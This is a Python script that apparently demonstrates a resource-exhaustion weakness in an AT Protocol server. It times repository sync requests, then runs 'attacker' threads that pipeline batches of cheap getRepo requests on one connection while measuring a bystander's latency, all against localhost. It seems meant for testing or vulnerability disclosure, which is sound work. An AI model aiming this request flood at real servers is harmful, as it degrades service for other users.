import sys, time, socket, threading, statistics
sys.path.insert(0, ".")
from raw import raw
PORT = int(sys.argv[1]) if len(sys.argv) > 1 else 25830
C = "did:plc:cccccccccccccccccccccccc"
REV = "3n74wodl22222"
def timed(target):
    t = time.time()
    out, end, _ = raw(f"GET {target} HTTP/1.1\r\nHost: a\r\nConnection: close\r\n\r\n".encode(), port=PORT, timeout=60)
    return time.time() - t, len(out)
print("getRepo full           : %.3fs, %d bytes" % timed(f"/xrpc/com.atproto.sync.getRepo?did={C}"))
for _ in range(3):
    print("getRepo since=<its rev>: %.3fs, %d bytes" % timed(f"/xrpc/com.atproto.sync.getRepo?did={C}&since={REV}"))
print("getLatestCommit        : %.4fs, %d bytes" % timed(f"/xrpc/com.atproto.sync.getLatestCommit?did={C}"))

# Now: one attacker connection pipelining since-requests and reading the small answers;
# meanwhile a bystander measures getLatestCommit latency.
def bystander(n, label):
    lat = []
    for _ in range(n):
        lat.append(timed(f"/xrpc/com.atproto.sync.getLatestCommit?did={C}")[0])
    lat.sort()
    print(f"{label}: bystander getLatestCommit over {n} requests: median {statistics.median(lat)*1000:.1f} ms, p90 {lat[int(n*0.9)]*1000:.1f} ms, max {lat[-1]*1000:.1f} ms")
bystander(50, "idle server      ")
stop = False
sent = [0]
def attacker():
    s = socket.create_connection(("127.0.0.1", PORT))
    req = f"GET /xrpc/com.atproto.sync.getRepo?did={C}&since={REV} HTTP/1.1\r\nHost: a\r\n\r\n".encode()
    s.settimeout(30)
    while not stop:
        s.sendall(req * 20)       # 20 pipelined requests, about 2.4 kB
        sent[0] += 20
        got = 0
        # each answer ends with the last chunk
        buf = b""
        while buf.count(b"\r\n0\r\n\r\n") < 20:
            b = s.recv(65536)
            if not b: return
            buf += b
    s.close()
for nattack in (1, 4):
    stop = False; sent[0] = 0
    ths = [threading.Thread(target=attacker, daemon=True) for _ in range(nattack)]
    t0 = time.time()
    for t in ths: t.start()
    time.sleep(0.3)
    bystander(30, f"{nattack} attacker conn(s)")
    stop = True
    for t in ths: t.join()
    dt = time.time() - t0
    print(f"   attacker sent {sent[0]} requests ({sent[0]*120/1000:.0f} kB) in {dt:.1f}s")
